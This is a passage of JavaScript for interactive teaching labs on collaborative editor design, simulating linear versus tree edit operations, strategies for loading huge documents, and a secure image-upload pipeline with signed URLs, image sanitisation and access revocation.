        if (b.nl != null) map[b.nl] = pos;
        pos++;
      }
      let list = null;
      blocks.forEach((b) => {
        if (b.kind === 'para' && b.blk === 'li') {
          if (!list) { list = { t: 'bullet_list', kids: [] }; rootN.kids.push(list); pos++; }
          const li = { t: 'list_item', kids: [] }; list.kids.push(li); pos++;
          para(b, li, 'paragraph'); pos++;
          return;
        }
        if (list) { pos++; list = null; }
        if (b.kind === 'para') para(b, rootN, b.blk === 'h1' ? 'heading' : 'paragraph', b.blk === 'h1' ? 'level=1' : '');
        else {
          const t = { t: 'table', kids: [] }; rootN.kids.push(t); map[b.idx] = pos; pos++;
          b.rows.forEach((r) => {
            const rn = { t: 'table_row', kids: [] }; t.kids.push(rn); map[r.idx] = pos; pos++;
            r.cells.forEach((cl) => {
              const cn = { t: 'table_cell', kids: [] }; rn.kids.push(cn); map[cl.idx] = pos; pos++;
              para({ items: cl.items, nl: null }, cn, 'paragraph'); pos++;
            });
            pos++;
          });
          map[b.end] = pos; pos++;
        }
      });
      if (list) pos++;
      map[len] = pos;
      const count = (n) => 1 + (n.kids || []).reduce((s, k) => s + count(k), 0);
      const depth = (n) => 1 + Math.max(0, ...(n.kids || []).map(depth));
      return { root: rootN, map, nodes: count(rootN), depth: depth(rootN) };
    }

    function runs(d) {
      const out = [];
      let cur = null;
      d.forEach((c0, i) => {
        if (!isText(c0)) { cur = null; out.push({ s: i, e: i + 1, special: c0 }); return; }
        const k = markKey(c0.a);
        if (cur && cur.k === k) { cur.e = i + 1; cur.text += c0.ch; }
        else { cur = { s: i, e: i + 1, k, text: c0.ch, a: c0.a }; out.push(cur); }
      });
      return out;
    }

    function attrsStr(a) {
      const o = [];
      if (a.b) o.push('bold'); if (a.i) o.push('italic'); if (a.link) o.push('link:"' + a.link + '"');
      return o.length ? '{' + o.join(', ') + '}' : '{}';
    }
    function treeHtml(n) {
      const label = n.t === 'text'
        ? '<span>text "' + esc(n.text) + '"</span>' + (n.marks.length ? ' <span class="mk2">[' + n.marks.join(', ') + ']</span>' : '')
        : '<span class="nt">' + n.t + (n.attrs ? '(' + esc(n.attrs) + ')' : '') + '</span>';
      return '<li>' + label + (n.kids && n.kids.length ? '<ul>' + n.kids.map(treeHtml).join('') + '</ul>' : '') + '</li>';
    }
    function prevHtml(n) {
      const kids = () => (n.kids || []).map(prevHtml).join('');
      switch (n.t) {
        case 'doc': return kids();
        case 'heading': return '<h3>' + (kids() || '&nbsp;') + '</h3>';
        case 'paragraph': return '<p>' + (kids() || '&nbsp;') + '</p>';
        case 'bullet_list': return '<ul>' + kids() + '</ul>';
        case 'list_item': return '<li>' + kids() + '</li>';
        case 'table': return '<table>' + kids() + '</table>';
        case 'table_row': return '<tr>' + kids() + '</tr>';
        case 'table_cell': return '<td>' + kids() + '</td>';
        case 'image': return '<span class="dm-img">🖼 ' + esc(n.attrs) + '</span>';
        default: {
          let h = esc(n.text);
          if (n.a.b) h = '<b>' + h + '</b>';
          if (n.a.i) h = '<i>' + h + '</i>';
          if (n.a.link) h = '<span class="dm-l">' + h + '</span>';
          return h;
        }
      }
    }

    function sel() {
      const f = +$('#dm-from').value, t = +$('#dm-to').value;
      return [Math.min(f, t), Math.max(f, t)];
    }

    function render() {
      const [lo, hi] = sel();
      $('#dm-from-v').textContent = $('#dm-from').value;
      $('#dm-to-v').textContent = $('#dm-to').value;
      $('#dm-strip').innerHTML = doc.map((c0, i) => {
        let cls = 'ch', txt;
        if (c0.ch === '\n') { cls += ' nl'; txt = '¶'; }
        else if (MARKERS[c0.ch]) { cls += ' mk'; txt = MARKERS[c0.ch]; }
        else if (c0.ch === OBJ) { cls += ' obj'; txt = '🖼'; }
        else txt = c0.ch === ' ' ? '·' : esc(c0.ch);
        if (i >= lo && i < hi) cls += ' sel';
        const st = (c0.a.b ? ' dm-b' : '') + (c0.a.i ? ' dm-i' : '') + (c0.a.link ? ' dm-l' : '');
        return '<span class="' + cls + '" data-i="' + i + '" title="index ' + i + '"><span class="' + st + '">' + txt + '</span><i>' + i + '</i></span>';
      }).join('') + '<span class="ch nl" data-i="' + doc.length + '" title="end of doc">∎<i>' + doc.length + '</i></span>';

      const pr = parse(doc);
      const b = build(pr.blocks, doc.length);
      $('#dm-runs').innerHTML = runs(doc).map((r) => {
        if (r.special) {
          const ch = r.special.ch;
          if (ch === '\n') return '<div>[' + r.s + '] ¶ paragraph ' + (r.special.blk === 'h1' ? '{namedStyle: HEADING_1}' : r.special.blk === 'li' ? '{bullet: list_1, nesting 0}' : '{NORMAL_TEXT}') + '</div>';
          if (ch === OBJ) return '<div style="color:#6ee7b7">[' + r.s + '] ￼ embed {blob_id: ' + r.special.blob + '}</div>';
          return '<div style="color:#e9d5ff">[' + r.s + '] ' + MARKERS[ch] + ' ' + MARKER_NAME[ch] + '</div>';
        }
        return '<div>[' + r.s + ',' + r.e + ') "' + esc(r.text) + '" ' + (r.k ? '<span style="color:#fbbf24">' + attrsStr(r.a) + '</span>' : '{}') + '</div>';
      }).join('');
      $('#dm-tree').innerHTML = '<ul>' + treeHtml(b.root) + '</ul>';
      $('#dm-prev').innerHTML = prevHtml(b.root);
      const textRuns = runs(doc).filter((r) => !r.special).length;
      setStat(root, '#dm-s-len', String(doc.length));
      setStat(root, '#dm-s-runs', String(textRuns));
      setStat(root, '#dm-s-nodes', b.nodes + ' / ' + b.depth, b.depth > 5 ? 'warn' : '');
      const skew = b.map[hi] - hi;
      setStat(root, '#dm-s-skew', (skew >= 0 ? '+' : '') + skew, Math.abs(skew) > 6 ? 'warn' : '');
      return b;
    }

    function showSel() {
      const [lo, hi] = sel();
      const b = build(parse(doc).blocks, doc.length);
      const txt = doc.slice(lo, hi).map((c0) => (c0.ch === '\n' ? '¶' : MARKERS[c0.ch] || (c0.ch === OBJ ? '🖼' : c0.ch))).join('');
      setMsg('Selection linear [' + lo + ', ' + hi + ') = "' + esc(txt) + '"  ↔  tree positions [' + b.map[lo] + ', ' + b.map[hi] + ') — the tree counts every node open/close token.', '');
    }
    function setMsg(html, tone) { const m = $('#dm-msg'); m.innerHTML = html; m.className = 'msg' + (tone ? ' ' + tone : ''); }
    function syncSliders(lo, hi) {
      ['#dm-from', '#dm-to'].forEach((id) => { $(id).max = String(doc.length); });
      $('#dm-from').value = String(Math.min(lo, doc.length));
      $('#dm-to').value = String(Math.min(hi, doc.length));
    }

    function apply() {
      const [lo, hi] = sel();
      const op = $('#dm-op').value;
      const before = build(parse(doc).blocks, doc.length);
      const M = before.map;
      const pf = M[lo], pt = M[hi];
      const next = clone(doc);
      let lin, delta, tree, newSel = [lo, hi];
      if (op === 'bold' || op === 'italic' || op === 'link') {
        const key = op === 'bold' ? 'b' : op === 'italic' ? 'i' : 'link';
        const idx = [];
        for (let i = lo; i < hi; i++) if (isText(next[i])) idx.push(i);
        if (!idx.length) return setMsg('The range has no text characters to style (markers, ¶ and images are skipped).', 'bad');
        const all = idx.every((i) => next[i].a[key]);
        idx.forEach((i) => { if (all) delete next[i].a[key]; else next[i].a[key] = op === 'link' ? 'https://go/q3' : true; });
        const name = op === 'bold' ? 'bold' : op === 'italic' ? 'italic' : 'link';
        const v = all ? null : op === 'link' ? { url: 'https://go/q3' } : true;
        lin = { updateTextStyle: { range: { startIndex: lo, endIndex: hi }, textStyle: { [name]: v }, fields: name } };
        delta = [{ retain: lo }, { retain: hi - lo, attributes: { [name]: op === 'link' && v ? 'https://go/q3' : v } }];
        tree = (all ? 'RemoveMarkStep' : 'AddMarkStep') + '(from=' + pf + ', to=' + pt + ', mark=' + (op === 'bold' ? 'strong' : op === 'italic' ? 'em' : 'link{href:"https://go/q3"}') + ')';
      } else if (op === 'h1' || op === 'li' || op === 'p') {
        const paras = parse(doc).blocks.filter((b) => b.kind === 'para' && lo <= b.nl && Math.max(hi, lo + 1) > pStart(b));
        if (!paras.length) return setMsg('Put the selection on a top-level paragraph (table cells keep normal style in this simplified model).', 'bad');
        paras.forEach((b) => { next[b.nl].blk = op; });
        const s = pStart(paras[0]), e = paras[paras.length - 1].nl + 1;
        lin = op === 'li'
          ? { createParagraphBullets: { range: { startIndex: s, endIndex: e }, bulletPreset: 'BULLET_DISC_CIRCLE_SQUARE' } }
          : [{ deleteParagraphBullets: { range: { startIndex: s, endIndex: e } } }, { updateParagraphStyle: { range: { startIndex: s, endIndex: e }, paragraphStyle: { namedStyleType: op === 'h1' ? 'HEADING_1' : 'NORMAL_TEXT' }, fields: 'namedStyleType' } }];
        delta = [];
        let at = 0;
        paras.forEach((b) => { delta.push({ retain: b.nl - at }, { retain: 1, attributes: op === 'h1' ? { header: 1, list: null } : op === 'li' ? { list: 'bullet', header: null } : { header: null, list: null } }); at = b.nl + 1; });
        const from = M[s] - 1, to = M[paras[paras.length - 1].nl] + 1;
        const wasLi = paras.some((b) => b.blk === 'li');
        if (op === 'li') tree = (wasLi ? '(already a list item) ' : '') + 'wrapIn(bullet_list) → ReplaceAroundStep(from=' + from + ', to=' + to + ', gapFrom=' + from + ', gapTo=' + to + ', insert=2, slice=Slice(bullet_list(list_item())), structure=true)  // one per contiguous run';
        else tree = (wasLi ? 'liftListItem → ReplaceAroundStep(from=' + (from - 2) + ', to=' + (to + 2) + ', gapFrom=' + from + ', gapTo=' + to + ', insert=0, structure=true)\n' : '') + paras.map((b) => 'SetNodeMarkup(pos=' + (M[pStart(b)] - 1) + ', type=' + (op === 'h1' ? 'heading, attrs={level:1}' : 'paragraph') + ')').join('\n');
      } else if (op === 'type') {
        const inherit = lo > 0 && isText(next[lo - 1]) ? next[lo - 1].a : {};
        const ins = 'new '.split('').map((ch) => ({ ch, a: Object.assign({}, inherit) }));
        next.splice(lo, 0, ...ins);
        lin = { insertText: { location: { index: lo }, text: 'new ' } };
        delta = [{ retain: lo }, Object.keys(inherit).length ? { insert: 'new ', attributes: inherit } : { insert: 'new ' }];
        tree = 'ReplaceStep(from=' + pf + ', to=' + pf + ', slice=Slice(text("new ")' + (marksOf(inherit).length ? '[' + marksOf(inherit).join(',') + ']' : '') + ', openStart=0, openEnd=0))';
        newSel = [lo, lo + 4];
      } else if (op === 'image') {
        const id = 'b_' + (0x7f3a10 + 4099 * ++blobN).toString(16);
        next.splice(lo, 0, { ch: OBJ, a: {}, blob: id });
        lin = { insertInlineImage: { location: { index: lo }, blobId: id, objectSize: { width: 800, height: 450 } } };
        delta = [{ retain: lo }, { insert: { image: 'blob:' + id } }];
        tree = 'ReplaceStep(from=' + pf + ', to=' + pf + ', slice=Slice(image{blob:"' + id + '", w:800, h:450}))';
        newSel = [lo, lo + 1];
      } else if (op === 'table') {
        const blk = parse(doc).blocks.find((b) => b.kind === 'para' && lo >= pStart(b) && lo <= b.nl);
        if (!blk) return setMsg('Put "From" inside a top-level paragraph; the table is inserted after it.', 'bad');
        const at = blk.nl + 1;
        const seq = [TS, RS, CS, 'A', '1', CS, 'B', '1', RS, CS, 'A', '2', CS, 'B', '2', TE];
        next.splice(at, 0, ...seq.map((ch) => ({ ch, a: {} })));
        lin = { insertTable: { rows: 2, columns: 2, location: { index: at } }, '// expands to insert': seq.join('') };
        delta = [{ retain: at }, { insert: seq.join('') }];
        const p = M[blk.nl] + 1;
        tree = 'ReplaceStep(from=' + p + ', to=' + p + ', slice=Slice(table(table_row(table_cell(paragraph("A1")), table_cell(paragraph("B1"))), table_row(table_cell(paragraph("A2")), table_cell(paragraph("B2"))))))';
        newSel = [at, at + seq.length];
      } else {
        if (hi === lo) return setMsg('Select a non-empty range to delete.', 'bad');
        next.splice(lo, hi - lo);
        lin = { deleteContentRange: { range: { startIndex: lo, endIndex: hi } } };
        delta = [{ retain: lo }, { delete: hi - lo }];
        const crosses = doc.slice(lo, hi).some((c0) => c0.ch === '\n');
        tree = 'ReplaceStep(from=' + pf + ', to=' + pt + ', slice=Slice.empty)' + (crosses ? '\n// crosses a paragraph boundary: the close/open tokens are deleted too, so the two paragraphs JOIN (openStart/openEnd > 0)' : '');
        newSel = [lo, lo];
      }
      const linTxt = JSON.stringify(lin, null, 1) + '\n// Delta form: ' + JSON.stringify(delta);
      const v = parse(next);
      if (v.err) {
        $('#dm-oplin').textContent = '✗ REJECTED by validator\n' + linTxt;
        $('#dm-optree').textContent = '✗ ' + tree + '\n// ProseMirror: the step fails to apply (schema: "Invalid content for node") — the bad state is unrepresentable';
        return setMsg('<b>Rejected:</b> ' + esc(v.err) + '. In the linear model the op is <i>representable but invalid</i>, so the collab server must refuse it, or the client must widen the delete to whole structures before sending. In the tree model the schema makes it unrepresentable.', 'bad');
      }
      doc = next;
      syncSliders(newSel[0], newSel[1]);
      $('#dm-oplin').textContent = linTxt + '\n// ' + JSON.stringify(lin).length + ' B as JSON';
      $('#dm-optree').textContent = tree;
      render();
      const after = build(parse(doc).blocks, doc.length);
      setMsg('Applied. Linear op addresses [' + lo + ', ' + hi + '); the tree step addresses [' + pf + ', ' + pt + ') — same text, different numbers. Tree now has ' + after.nodes + ' nodes; the linear model is still one sequence of ' + doc.length + ' chars.', 'good');
    }

    $('#dm-strip').addEventListener('click', (e) => {
      const el = e.target.closest('.ch');
      if (!el) return;
      const i = +el.dataset.i;
      if (e.shiftKey && anchor != null) { syncSliders(Math.min(anchor, i), Math.max(anchor, i) + 1); }
      else { anchor = i; syncSliders(i, Math.min(i + 1, doc.length)); }
      render(); showSel();
    });
    ['#dm-from', '#dm-to'].forEach((id) => $(id).addEventListener('input', () => { render(); showSel(); }));
    $('#dm-apply').addEventListener('click', apply);
    $('#dm-reset').addEventListener('click', () => {
      seed(); syncSliders(13, 19); render(); showSel();
      $('#dm-oplin').textContent = '–'; $('#dm-optree').textContent = '–';
    });
    seed();
    syncSliders(13, 19);
    render();
    showSel();
  }

  // ---------------- Lab 2: huge-doc loader ----------------
  function wireHugeLab(root, ctx) {
    const $ = (s) => root.querySelector(s);
    const DEV = { desktop: { cpu: 1, budget: 4096 }, laptop: { cpu: 1.8, budget: 2048 }, mobile: { cpu: 4.5, budget: 350 } };
    const NET = { wifi: { bw: 6.25e6, rtt: 20 }, '4g': { bw: 1.25e6, rtt: 60 }, '3g': { bw: 0.19e6, rtt: 200 } };
    const APP = 60, PAGE_MB = 0.6, IMG_DEC = 1.9, IMG_WIRE = 60e3, CHUNK = 64000, CPP = 3000;
    const STRAT_NAME = { full: 'Full load', chunked: 'Chunked', virtual: 'Chunked + virtualized' };
    const mem = {};
    let run = null, playT = null;

    function plan() {
      const chars = +$('#hd-chars').value, imgs = +$('#hd-imgs').value;
      const dev = DEV[$('#hd-device').value], net = NET[$('#hd-net').value], strat = $('#hd-strat').value;
      const pages = Math.max(1, Math.ceil(chars / CPP));
      const L = 12 * dev.cpu;
      const parseMs = (n) => n * 0.0004 * dev.cpu;
      const xfer = (bytes) => (bytes / net.bw) * 1000;
      const imgOn = new Array(pages).fill(0);
      for (let k = 0; k < imgs; k++) imgOn[Math.min(pages - 1, Math.floor(((k + 0.5) * pages) / imgs))]++;
      const fetchT = new Array(pages), layT = new Array(pages).fill(Infinity), imgT = new Array(pages).fill(Infinity);
      const bpc = strat === 'virtual' ? 12 : 60;
      let ttfp, freeze, endT;
      const hs = 3 * net.rtt;
      if (strat === 'full') {
        const dl = xfer(chars * 1.1);
        for (let p = 0; p < pages; p++) fetchT[p] = hs + (dl * (p + 1)) / pages;
        const t0 = hs + dl + parseMs(chars);
        for (let p = 0; p < pages; p++) layT[p] = t0 + (p + 1) * L;
        ttfp = t0 + pages * L;
        freeze = parseMs(chars) + pages * L;
        let ti = ttfp;
        for (let p = 0; p < pages; p++) if (imgOn[p]) { ti += xfer(imgOn[p] * IMG_WIRE) + net.rtt / 6; imgT[p] = ti; }
        endT = Math.max(ti, ttfp);
      } else {
        const firstChars = Math.min(chars, CHUNK);
        const t0 = hs + xfer(firstChars * 1.1 + 2000);
        const per = xfer(CHUNK * 1.1);
        for (let p = 0; p < pages; p++) {
          const ch = Math.floor((p * CPP) / CHUNK);
          fetchT[p] = ch === 0 ? t0 : t0 + net.rtt + ch * per;
        }
        const first = Math.min(3, pages);
        let tl = t0 + parseMs(firstChars);
        for (let p = 0; p < first; p++) { tl += L; layT[p] = tl; }
        ttfp = tl;
        const lastLaid = strat === 'virtual' ? Math.min(pages, 8) : pages;
        for (let p = first; p < lastLaid; p++) { tl = Math.max(tl, fetchT[p]) + L; layT[p] = tl; }
        let ti = ttfp;
        for (let p = 0; p < lastLaid; p++) if (imgOn[p]) { ti = Math.max(ti, layT[p]) + xfer(imgOn[p] * IMG_WIRE) + net.rtt / 6; imgT[p] = ti; }
        freeze = Math.max(parseMs(CHUNK), L);
        endT = Math.max(ti, tl, fetchT[pages - 1] + parseMs(Math.min(chars, CHUNK)));
      }
      endT = Math.max(endT, ttfp) * 1.04 + 50;
      function memAt(t) {
        let fetchedChars = 0, laid = 0, dec = 0;
        for (let p = 0; p < pages; p++) {
          if (fetchT[p] <= t) fetchedChars += Math.min(CPP, chars - p * CPP);
          if (layT[p] <= t) laid++;
          if (imgT[p] <= t) dec += imgOn[p];
        }
        if (strat === 'full' && t < hs + xfer(chars * 1.1) + parseMs(chars)) fetchedChars *= 0.2;
        return APP + (fetchedChars * bpc) / 1e6 + laid * PAGE_MB + dec * IMG_DEC;
      }
      let crashT = null;
      const N = 60;
      for (let i = 1; i <= N * 4; i++) { const t = (endT * i) / (N * 4); if (memAt(t) > dev.budget) { crashT = t; break; } }
      return { chars, imgs, dev, net, strat, pages, L, imgOn, fetchT, layT, imgT, ttfp, freeze, endT, memAt, crashT, xfer, view: 0 };
    }

    function paint(r, t, view) {
      const html = [];
      for (let p = 0; p < r.pages; p++) {
        let cls = '';
        const laid = r.layT[p] <= t && (!r.evict || !r.evict(p));
        if (laid) cls = 'l'; else if (r.fetchT[p] <= t) cls = 'f';
        if (p >= view && p < view + 2) cls += ' v';
        if (r.imgOn[p] && r.imgT[p] <= t && laid) cls += ' img';
        html.push('<i class="' + cls + '" title="page ' + (p + 1) + (r.imgOn[p] ? ', ' + r.imgOn[p] + ' image(s)' : '') + '"></i>');
      }
      $('#hd-map').innerHTML = html.join('');
    }
    function fmtMs(ms) { return ms >= 1000 ? (ms / 1000).toFixed(1) + ' s' : Math.round(ms) + ' ms'; }

    function drawChart() {
      const budget = DEV[$('#hd-device').value].budget;
      const colors = { full: '#ef4444', chunked: '#eab308', virtual: '#22c55e' };
      const series = Object.keys(mem).map((k) => ({ name: STRAT_NAME[k] + ' (MB)', color: colors[k], data: mem[k] }));
      const n = Math.max(2, ...series.map((s) => s.data.length));
      if (budget <= 400) series.push({ name: 'phone tab budget', color: '#94a3b8', data: new Array(n).fill(budget) });
      sim.lineChart($('#hd-chart'), { series, xLabel: 'load progress →', fmtY: (v) => Math.round(v) + ' MB' });
    }

    function open() {
      if (playT) { playT.cancel && playT.cancel(); }
      const r = plan();
      run = r;
      $('#hd-crash').className = 'crash';
      setStat(root, '#hd-s-jump', '–');
      const stopAt = r.crashT != null ? r.crashT : r.endT;
      const frames = 50;
      let f = 0;
      const data = [];
      let peak = 0;
      const tick = () => {
        f++;
        const t = (stopAt * f) / frames;
        const m = r.memAt(t);
        peak = Math.max(peak, m);
        data.push(m);
        paint(r, t, 0);
        mem[r.strat] = data.slice();
        drawChart();
        setStat(root, '#hd-s-mem', Math.round(m) + ' MB', m > r.dev.budget ? 'bad' : m > r.dev.budget * 0.7 ? 'warn' : 'good');
        if (f >= frames) {
          clearInterval(handle);
          finish(r, stopAt, peak);
        }
      };
      root.querySelector('#hd-s-mem .stat-label').textContent = 'Peak memory (tab budget ' + sim.fmt(r.dev.budget) + ' MB)';
      const handle = ctx.interval(tick, 45);
      playT = { cancel: () => clearInterval(handle) };
      $('#hd-msg').textContent = 'Opening ' + sim.fmt(r.chars) + ' chars (' + r.pages + ' pages, ' + r.imgs + ' images) with ' + STRAT_NAME[r.strat] + '…';
    }

    function finish(r, stopAt, peak) {
      const crashed = r.crashT != null;
      const wireB = (() => {
        let b = 0;
        for (let p = 0; p < r.pages; p++) {
          if (r.fetchT[p] <= stopAt) b += Math.min(CPP, r.chars - p * CPP) * 1.1;
          if (r.imgT[p] <= stopAt) b += r.imgOn[p] * IMG_WIRE;
        }
        return b;
      })();
      setStat(root, '#hd-s-ttfp', crashed && r.crashT < r.ttfp ? 'never (crashed)' : fmtMs(r.ttfp), crashed && r.crashT < r.ttfp ? 'bad' : r.ttfp > 3000 ? 'bad' : r.ttfp > 1000 ? 'warn' : 'good');
      setStat(root, '#hd-s-freeze', fmtMs(r.freeze), r.freeze > 1000 ? 'bad' : r.freeze > 100 ? 'warn' : 'good');
      setStat(root, '#hd-s-mem', Math.round(peak) + ' MB', crashed ? 'bad' : peak > r.dev.budget * 0.7 ? 'warn' : 'good');
      setStat(root, '#hd-s-bytes', sim.fmtBytes(wireB));
      if (crashed) {
        const c0 = $('#hd-crash');
        c0.className = 'crash on';
        c0.textContent = '💥 Tab killed at ' + fmtMs(r.crashT) + ': memory passed the ' + r.dev.budget + ' MB budget' + (r.crashT > r.ttfp ? ' AFTER the user started reading and typing' : ' before anything was painted') + '. Unsynced ops are lost unless the pending queue is persisted.';
        $('#hd-msg').textContent = r.strat === 'chunked' ? 'Chunking fixed first paint but not memory: laying out every page and decoding every image still exceeds the budget. Bound memory by the viewport → virtualized.' : 'Full load = download + parse + lay out ' + r.pages + ' pages + decode ' + r.imgs + ' images before first paint. Try "Chunked + virtualized".';
      } else {
        $('#hd-msg').textContent = r.strat === 'virtual'
          ? 'Only ' + Math.min(r.pages, 8) + ' pages are laid out; the rest is compact text (≈ ' + Math.round((r.chars * 12) / 1e6) + ' MB). Memory now depends on the viewport, not the doc. Try "Jump to 80 %".'
          : 'Loaded. Compare peak memory and the freeze with the other strategies (the chart keeps one line per strategy).';
      }
    }

    function jump() {
      const r = run;
      if (!r) { $('#hd-msg').textContent = 'Open the doc first.'; return; }
      if (r.crashT != null) { setStat(root, '#hd-s-jump', 'tab is dead', 'bad'); return; }
      const q = Math.min(r.pages - 2, Math.floor(r.pages * 0.8));
      let ms;
      if (r.strat === 'virtual') {
        const imgN = (r.imgOn[q] || 0) + (r.imgOn[q + 1] || 0);
        ms = 2 * r.L + (imgN ? r.net.rtt + r.xfer(imgN * IMG_WIRE) : 0);
        const lo = Math.max(0, q - 3), hi = Math.min(r.pages, q + 5);
        const t = r.endT;
        r.evict = (p) => p < lo || p >= hi;
        for (let p = lo; p < hi; p++) { r.layT[p] = Math.min(r.layT[p], t); if (r.imgOn[p]) r.imgT[p] = Math.min(r.imgT[p], t); }
        paint(r, t, q);
        $('#hd-msg').textContent = 'Jumped to page ' + (q + 1) + ': pages ' + (lo + 1) + '–' + hi + ' laid out, the earlier ones evicted back to compact text. ' + (imgN ? imgN + ' image(s) fetched at w=800.' : '');
      } else {
        ms = 16;
        paint(r, r.endT, q);
        $('#hd-msg').textContent = 'Instant because everything is already laid out. That memory is exactly what kills phones.';
      }
      setStat(root, '#hd-s-jump', fmtMs(ms), ms > 500 ? 'warn' : 'good');
    }

    $('#hd-imgs').addEventListener('input', () => { $('#hd-imgs-v').textContent = $('#hd-imgs').value; });
    ['#hd-chars', '#hd-imgs', '#hd-device', '#hd-net'].forEach((id) => $(id).addEventListener('change', () => { Object.keys(mem).forEach((k) => delete mem[k]); drawChart(); }));
    $('#hd-load').addEventListener('click', open);
    $('#hd-jump').addEventListener('click', jump);
    const r0 = plan();
    paint(r0, -1, 0);
    drawChart();
  }

  // ---------------- Lab 3: image upload flow ----------------
  function wireUploadLab(root, ctx) {
    const $ = (s) => root.querySelector(s);
    const NODES = [['client', '💻 Uploader'], ['api', 'API tier'], ['sql', 'blobs (SQL)'], ['gcs', 'GCS bucket'], ['pubsub', 'Pub/Sub'], ['worker', 'Image worker'], ['collab', 'Collab server'], ['cdn', 'CDN edge'], ['viewer', '👀 Viewer']];
    $('#iu-nodes').innerHTML = NODES.map((n, i) => (i ? '<span class="arr">→</span>' : '') + '<div class="node" id="iu-n-' + n[0] + '">' + n[1] + '</div>').join('');
    const log = sim.logger($('#iu-log'), { max: 80 });
    let timers = [];
    let runId = 0;

    function build() {
      const path = $('#iu-path').value, size = +$('#iu-size').value, fail = $('#iu-fail').value, cdn = $('#iu-cdn').value, dup = $('#iu-dup').checked;
      const up = (size / 1.25) * 1000;
      const S = [];
      const add = (who, title, detail, ms, st) => S.push({ who, title, detail, ms, st: st || 'done' });
      add(['client'], 'Local preview + SHA-256', 'blob: URL shown instantly; hash computed in a Web Worker (' + Math.round(size * 8) + ' ms)', 0);
      add(['client', 'api'], 'POST /blobs:initiate', '{sha256, bytes: ' + size + ' MB, mime: "image/' + (fail === 'mime' ? 'png" (claimed)' : 'jpeg"') + '} → authz editor ✓, quota ✓', 80);
      if (size > 50) {
        add(['api'], '400 INVALID_ARGUMENT: image > 50 MB', 'Rejected at initiate: zero bytes uploaded, zero bytes stored. The client offers to downscale before upload.', 10, 'fail');
        return { S, path, size, fail, cdn, dup, ended: 'rejected' };
      }
      if (dup) {
        add(['api', 'sql'], 'Dedupe hit', 'SELECT id FROM blobs WHERE tenant_id=$1 AND sha256=$2 AND status=\'ready\' → b_7f3a… (uploaded by a teammate yesterday). No upload, no processing.', 15);
        ['Signed URL', 'Upload bytes', 'Finalize notification', 'Process image'].forEach((t) => add([], t, 'skipped: bytes already stored', 0, 'skip'));
      } else {
        add(['api', 'sql'], 'Dedupe miss → INSERT blobs (pending)', 'object_key = uploads/{doc_id}/{blob_id}, never a user-chosen name', 15);
        if (path === 'signed') add(['api', 'client'], 'Return V4 signed PUT URL', 'expires 15 min, bound to content-type + content-length-range 0..' + size + ' MB', 20);
        else add(['api', 'client'], 'Return upload endpoint on the API tier', 'POST /v1/blobs/{id}/content — bytes will stream through our pods', 20);
        if (fail === 'expired') {
          if (path === 'signed') {
            add(['client', 'gcs'], 'PUT → 400 ExpiredToken', 'Laptop slept 40 min mid-upload; the 15-min URL expired. 38 % already uploaded (resumable session).', up * 0.38, 'warn');
            add(['client', 'api', 'gcs'], 'Re-initiate → fresh URL, resume at offset', 'Same sha256 → same pending blob row (idempotent); the resumable upload continues from the last committed byte.', 80 + up * 0.62);
          } else {
            add(['client', 'api', 'gcs'], 'Connection dropped → restart from byte 0', 'The proxy held a request open for minutes; the LB idle-timeout killed it. No resumability unless you build it.', up * 0.38, 'warn');
            add(['client', 'api', 'gcs'], 'Upload again through the API', 'All ' + size + ' MB again through our pods.', up);
          }
        } else if (path === 'signed') add(['client', 'gcs'], 'PUT bytes directly to GCS', size + ' MB at 10 Mbps up = ' + (up / 1000).toFixed(1) + ' s. API tier is not involved.', up);
        else add(['client', 'api', 'gcs'], 'Stream bytes through API pod → GCS', size + ' MB through our pod (' + (up / 1000).toFixed(1) + ' s holding a connection + buffers).', up * 1.05, 'warn');
        add(['gcs', 'pubsub'], 'OBJECT_FINALIZE → Pub/Sub', 'notification {bucket, name, size, md5}', 200);
        if (fail === 'worker') {
          add(['pubsub', 'worker'], 'Worker #1 OOM-killed', '"photo.png" declares 30 000 × 30 000 px = 3.6 GB decoded (decompression bomb). No ack.', 2500, 'fail');
          add(['pubsub', 'worker'], 'Redelivery after ack deadline (60 s) → worker #2', 'Reads only the header, checks the pixel limit (≤ 100 MP) BEFORE decoding → reject: blobs.status = failed. Idempotent by blob_id, so the redelivery was harmless.', 60000, 'warn');
          add(['client'], 'Client shows "couldn\'t process this image"', 'No embed op is ever sent, so collaborators never see a broken image. Poison messages go to a dead-letter topic after 5 attempts.', 300, 'fail');
          return { S, path, size, fail, cdn, dup, ended: 'failed' };
        }
        if (fail === 'mime') {
          add(['pubsub', 'worker'], 'Magic bytes say "<svg" — not a PNG', 'SVG can contain <script>. status = quarantined; never served. Even valid SVGs are rasterized and served only from the sandbox domain.', 400, 'fail');
          add(['client', 'collab'], 'Embed op rejected', 'The collab server validates embeds: blob must be status=ready and in the same tenant.', 100, 'fail');
          return { S, path, size, fail, cdn, dup, ended: 'quarantined' };
        }
        add(['pubsub', 'worker'], 'Sniff, strip EXIF, scan, renditions', 'w200/w800/w1600.webp written; GPS stripped; status = ready', 400 + size * 150);
      }
      add(['client', 'collab'], 'Embed op committed', 'insert(i, "\\uFFFC", {blob_id, w:1600, h:1200}) ≈ 200 B → rev N+1, broadcast in < 100 ms', 100);
      add(['collab', 'viewer', 'cdn'], 'Viewer fetches the rendition', cdn === 'signed' ? 'GET /img/{blob}?w=800&Expires=…&Signature=… (5 min) → edge validates signature → MISS → GCS → cached by blob+w' : 'GET /img/{uuid}?w=800 → MISS → GCS → cached (public, max-age=86400)', 150);
      if (fail === 'revoke') {
        add(['api'], 'Owner removes the viewer (10 min later)', 'ACL tuple deleted in the authz service.', 0, 'warn');
        if (cdn === 'public') add(['viewer', 'cdn'], 'Viewer re-opens the URL from history → 200 OK (CDN HIT)', 'The CDN never asks anyone. Works for 24 h, and forever for anyone who saved the bytes or keeps the cache warm.', 30, 'fail');
        else add(['viewer', 'cdn', 'api'], 'Old URL → 403 (expired); new URL → 403 (ACL)', 'The signed URL expired ≤ 5 min after it was minted, and the API refuses to mint another one.', 30);
      }
      return { S, path, size, fail, cdn, dup, ended: 'ok' };
    }

    function setNodes(who, st) {
      NODES.forEach(([id]) => { $('#iu-n-' + id).className = 'node' + (who.includes(id) ? (st === 'fail' ? ' down' : ' busy') : ''); });
    }

    function runFlow() {
      timers.forEach((h) => clearTimeout(h));
      timers = [];
      const my = ++runId;
      const r = build();
      log.clear();
      $('#iu-steps').innerHTML = r.S.map((s, i) => '<div class="st" id="iu-st-' + i + '"><span>' + (i + 1) + '</span><div>' + esc(s.title) + '<small>' + esc(s.detail) + '</small></div><span class="t">–</span></div>').join('');
      let t = 0, collabAt = null;
      r.S.forEach((s, i) => {
        timers.push(ctx.timeout(() => {
